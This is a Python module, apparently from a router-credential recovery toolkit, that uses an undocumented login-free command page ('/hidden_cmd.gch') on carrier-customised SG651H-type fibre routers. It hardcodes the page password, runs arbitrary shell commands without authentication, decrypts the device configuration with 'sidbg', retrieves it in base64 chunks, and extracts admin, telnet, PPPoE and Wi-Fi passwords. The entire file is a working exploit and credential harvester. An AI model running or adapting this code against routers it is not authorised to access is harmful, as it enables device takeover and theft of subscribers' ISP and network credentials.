# -*- coding: utf-8 -*-
"""联通定制 .gch 的免登录命令页 `/hidden_cmd.gch`（星网锐捷 SG651H 等）。

来源：issue #87（SG651H 成都联通，XGPON/4+1，实测）：
  * `GET /hidden_cmd.gch?pwd=aDm8H%25MdA` 返回带 `<textarea id="cmd_result">`
    的命令页，表单字段 `submit_cmds`、`IF_ACTION=ExecuteCommand`；
  * `POST` 同路径即可执行任意 shell 命令，**不需要登录**、不走 Web 登录失败计数；
  * 直接执行 `sidbg 1 DB decry /userconfig/cfg/db_user_cfg.xml` 生成
    `/tmp/debug-decry-cfg`，即可拿到 DevAuthInfo 超管口令；
  * 坑：textarea 输出约 4000 字符就截断，整份配置约 39 KB（base64 约 53 KB），
    需 `base64 <file> | dd bs=1 skip=N count=3000` 分片取回再本地拼装。

接口没有公开文档，字段/行为全部来自 issue #87 的手动验证。
只做两件事：解密配置 + 本地提取凭据；结束时删除 `/tmp/debug-decry-cfg`。
"""

import base64
import html as html_mod
import re
import urllib.parse

from .core import Http, log

CMD_PATH = "/hidden_cmd.gch"
DEFAULT_PWD = "aDm8H%MdA"
CFG_ENC = "/userconfig/cfg/db_user_cfg.xml"
CFG_DEC = "/tmp/debug-decry-cfg"

# textarea 约 4000 字符截断；每片取 3000 字节（base64 文本），留足余量
CHUNK = 3000
MAX_CHUNKS = 60


def _textarea(page):
    """取 <textarea id="cmd_result"> 里的内容（HTML 反转义）。"""
    for m in re.finditer(r"<textarea\b([^>]*)>(.*?)</textarea>", page or "", re.S | re.I):
        attrs = m.group(1).lower()
        if "cmd_result" in attrs or "cmd_result" in m.group(2).lower():
            return html_mod.unescape(m.group(2))
    return ""


class HiddenCmd:
    def __init__(self, host, port=80, pwd=DEFAULT_PWD, timeout=8):
        base = "http://%s" % host if port in (80, None) else "http://%s:%d" % (host, port)
        self.host, self.port = host, port
        self.pwd = pwd
        self.http = Http(base, timeout)
        self.timeout = timeout
        self.path = CMD_PATH + "?pwd=" + urllib.parse.quote(pwd, safe="")

    # ── 页面 / 命令 ──
    def page(self):
        body, st = self.http.get(self.path)
        return body or "", st

    def fingerprint(self):
        """命令页是否存在：页面带 cmd_result / submit_cmds / ExecuteCommand。"""
        try:
            body, st = self.page()
        except Exception as e:
            log("DEBUG", "hidden_cmd 页面读取失败：%s" % e)
            return False
        if st == 200 and ("cmd_result" in body and
                          ("submit_cmds" in body or "ExecuteCommand" in body)):
            return True
        return False

    def run(self, cmd):
        """在命令页执行一条 shell 命令，返回 textarea 输出。"""
        data = {"submit_cmds": cmd, "IF_ACTION": "ExecuteCommand"}
        try:
            body, st = self.http.post_form(self.path, data)
        except Exception as e:
            log("WARN", "hidden_cmd 执行失败：%s" % e)
            return ""
        out = _textarea(body)
        if not out:
            # 某些固件 POST 后不直接回结果，重新 GET 一次页面里的 textarea
            try:
                out = _textarea(self.page()[0])
            except Exception:
                out = ""
        return out

    # ── 文件取回（base64 + dd 分片）──
    def _b64_len(self, path):
        out = self.run("base64 %s | wc -c" % path)
        m = re.search(r"(\d+)", out or "")
        return int(m.group(1)) if m else 0

    def read_file_b64(self, path):
        """分片取回文件的 base64 文本，本地拼装并解码；失败返回 None。"""
        total = self._b64_len(path)
        if total <= 0:
            return None
        parts = []
        skip = 0
        for _ in range(MAX_CHUNKS):
            if skip >= total:
                break
            cmd = "base64 %s | dd bs=1 skip=%d count=%d 2>/dev/null" % (path, skip, CHUNK)
            chunk = self.run(cmd)
            if not chunk:
                log("WARN", "base64 分片 %d 为空（skip=%d）" % (len(parts), skip))
                return None
            parts.append(chunk)
            skip += len(chunk)
        else:
            log("WARN", "分片超过上限（%d 片），放弃" % MAX_CHUNKS)
            return None
        b64 = re.sub(r"\s+", "", "".join(parts))
        try:
            return base64.b64decode(b64, validate=False)
        except Exception as e:
            log("WARN", "base64 解码失败：%s" % e)
            return None

    # ── 配置解密与清理 ──
    def decrypt(self):
        self.run("sidbg 1 DB decry %s" % CFG_ENC)
        out = self.run("test -s %s && echo __OK__ || echo __NO__" % CFG_DEC)
        if "__OK__" not in (out or ""):
            log("WARN", "配置解密失败（%s 不存在）" % CFG_DEC)
            return False
        log("SHELL", "sidbg 1 DB decry → %s" % CFG_DEC)
        return True

    def cleanup(self):
        try:
            self.run("rm -f %s" % CFG_DEC)
        except Exception:
            pass


# ───────────────────── 本地解析（与 zte_web 一致的字段）─────────────────────
def table(xml, name):
    m = re.search(r'<Tbl name="%s"[^>]*>(.*?)</Tbl>' % re.escape(name), xml or "", re.S)
    return m.group(1) if m else ""


def rows(xml, name):
    out = []
    for blk in re.findall(r'<Row No="\d+">(.*?)</Row>', table(xml, name), re.S):
        out.append(dict(re.findall(r'<DM name="([A-Za-z_0-9]+)" val="([^"]*)"', blk)))
    return out


def parse_credentials(xml):
    """从解密后的 XML 提取凭据（DevAuthInfo / TelnetUser / WANCPPP / WLANPSK）。"""
    creds = {"web": [], "telnet": [], "pppoe": [], "wifi": []}
    for r in rows(xml, "DevAuthInfo"):
        if r.get("User"):
            creds["web"].append((r["User"], r.get("Pass", ""), r.get("Level", "")))
    for r in rows(xml, "TelnetUser"):
        if r.get("Username"):
            creds["telnet"].append((r["Username"], r.get("Password", "")))
    for r in rows(xml, "WANCPPP"):
        if r.get("UserName"):
            creds["pppoe"].append((r["UserName"], r.get("Password", "")))
    for r in rows(xml, "WLANPSK"):
        if r.get("KeyPassphrase"):
            creds["wifi"].append((r.get("ViewName", ""), r["KeyPassphrase"]))
    return creds


def extract(host, port=80, pwd=DEFAULT_PWD, timeout=8):
    """探测 → 解密 → 分片取回 → 解析 → 清理。返回 dict。"""
    c = HiddenCmd(host, port, pwd, timeout)
    if not c.fingerprint():
        log("WARN", "未找到免登录命令页 %s（pwd 可能不是默认值）" % CMD_PATH)
        return {"ok": False, "reason": "no_hidden_cmd"}

    log("DATA", "命中免登录命令页 %s" % CMD_PATH)
    xml = None
    try:
        if not c.decrypt():
            return {"ok": False, "reason": "decrypt_failed"}
        raw = c.read_file_b64(CFG_DEC)
        if not raw:
            return {"ok": False, "reason": "read_failed"}
        xml = raw.decode("utf-8", "replace")
        if "<Tbl" not in xml:
            log("WARN", "读到的配置里没有 <Tbl>（可能不是明文 XML）")
            return {"ok": False, "reason": "not_xml"}
    finally:
        c.cleanup()

    creds = parse_credentials(xml)
    for user, pw, lvl in creds["web"]:
        log("DATA", "Web 账号 %-12s %s  Level=%s" % (user, pw, lvl))
    for user, pw in creds["telnet"]:
        log("DATA", "Telnet   %-12s %s" % (user, pw))
    for user, pw in creds["pppoe"]:
        log("DATA", "PPPoE    %-12s %s" % (user, pw))
    for name, pw in creds["wifi"]:
        log("DATA", "WiFi     %-24s %s" % (name, pw))
    if not creds["web"]:
        log("WARN", "未解析出 DevAuthInfo（配置结构可能不同）")
        return {"ok": False, "reason": "no_web_cred", "creds": creds, "xml": xml}
    return {"ok": True, "creds": creds, "xml": xml}


def probe(host, port=80, timeout=5):
    """探测隐藏命令页；命中返回 True（供 probe / detect_family 使用）。"""
    try:
        return HiddenCmd(host, port, DEFAULT_PWD, timeout).fingerprint()
    except Exception:
        return False
